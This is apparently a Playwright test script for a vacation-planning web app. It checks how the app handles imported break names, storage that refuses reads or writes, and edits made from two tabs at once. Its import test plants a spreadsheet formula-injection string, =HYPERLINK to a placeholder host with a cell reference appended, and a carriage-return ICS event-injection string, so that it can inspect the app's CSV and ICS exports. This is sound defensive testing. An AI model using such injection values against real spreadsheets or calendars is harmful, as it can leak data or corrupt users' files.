// E6: exports with hostile names; storage that refuses; two tabs
const { open } = require("./h.js"); const fs = require("fs");
const mk = names => JSON.stringify({ v: 2, years: [2027, 2028, 2029], cur: 0, on: [0], theme: null, list: [{ name: "P", data: { years: [2027, 2028, 2029], pto: ["2027-05-28", "2027-11-26"], hold: [["2027-05-28", "h"], ["2027-11-26", "h"]], brk: [["2027-05-28", { name: names[0], days: ["2027-05-28"], user: true }], ["2027-11-26", { name: names[1], days: ["2027-11-26"], user: true }]], pin: { mode: "granted", cad: "semi", pay: null } }, sum: null }, null, null, null] });
(async () => { const H = await open(); const p = await H.page("2026-12-21T18:00:00");
  fs.writeFileSync("/tmp/exp.json", mk([`=HYPERLINK("http://example.invalid/?"&A1,"Memorial Day")`, "Trip\rBEGIN:VEVENT\rSUMMARY:injected"]));
  await p.setInputFiles("#disk-file", "/tmp/exp.json"); await p.waitForTimeout(500);
  console.log("break names held:", JSON.stringify(await p.evaluate(() => [...BRKNAME].map(([k, v]) => v.name))), "titles:", JSON.stringify(await p.evaluate(() => shownBreaks().map(brkTitle))));
  for (const k of ["gcsv", "ics"]) { const [d] = await Promise.all([p.waitForEvent("download"), p.evaluate(k => calFile(k), k)]); const f = await d.path(); const t = fs.readFileSync(f, "utf8"); console.log("---", d.suggestedFilename()); console.log(JSON.stringify(t.slice(0, 900))); }
  await H.close();
  // storage that refuses writes, and storage that throws on read
  for (const mode of ["setItem throws", "getItem throws", "no localStorage"]) { const T = await open(); const init = mode === "setItem throws" ? () => { Storage.prototype.setItem = () => { throw new DOMException("quota", "QuotaExceededError"); }; } : mode === "getItem throws" ? () => { Storage.prototype.getItem = () => { throw new DOMException("denied", "SecurityError"); }; Storage.prototype.setItem = () => { throw new DOMException("denied", "SecurityError"); }; } : () => { Object.defineProperty(window, "localStorage", { get() { throw new DOMException("denied", "SecurityError"); } }); };
    let q; try { q = await T.page("2026-12-21T18:00:00", init); const r = await q.evaluate(() => { setMode(false, false); CELLS.get(dayIndex(2027, 4, 28)).click(); scnKeep(); return { pto: PTO.size, notice: [...document.querySelectorAll("[role=status], [role=alert], .toast, #moved")].filter(e => !e.hidden && e.textContent.trim()).map(e => e.textContent.trim().slice(0, 80)) }; }); console.log(mode, JSON.stringify(r), "errors", JSON.stringify(T.log.err.slice(0, 3))); } catch (e) { console.log(mode, "PAGE DID NOT START", String(e).slice(0, 160), JSON.stringify(T.log.err.slice(0, 3))); } await T.close(); }
  // two tabs
  { const T = await open(); const a = await T.page("2026-12-21T18:00:00"), b = await T.page("2026-12-21T18:00:00");
    await a.evaluate(() => { setMode(false, false); CELLS.get(dayIndex(2027, 4, 28)).click(); scnKeep(); }); await b.waitForTimeout(300);
    await b.evaluate(() => { setMode(false, false); scnShow(1); CELLS.get(dayIndex(2027, 6, 2)).click(); CELLS.get(dayIndex(2027, 6, 6)).click(); scnKeep(); }); await a.waitForTimeout(300);
    await a.evaluate(() => { CELLS.get(dayIndex(2027, 8, 3)).click(); scnKeep(); }); await b.waitForTimeout(300);
    console.log("two tabs, stored PTO per plan:", await a.evaluate(() => JSON.parse(localStorage.getItem(SCN_KEY)).list.map(L => L && L.data ? L.data.pto.length : 0).join(",")), "(expected 2,2,0,0)"); await T.close(); }
})().catch(e => { console.error("FAIL", String(e).slice(0, 800)); process.exit(1); });
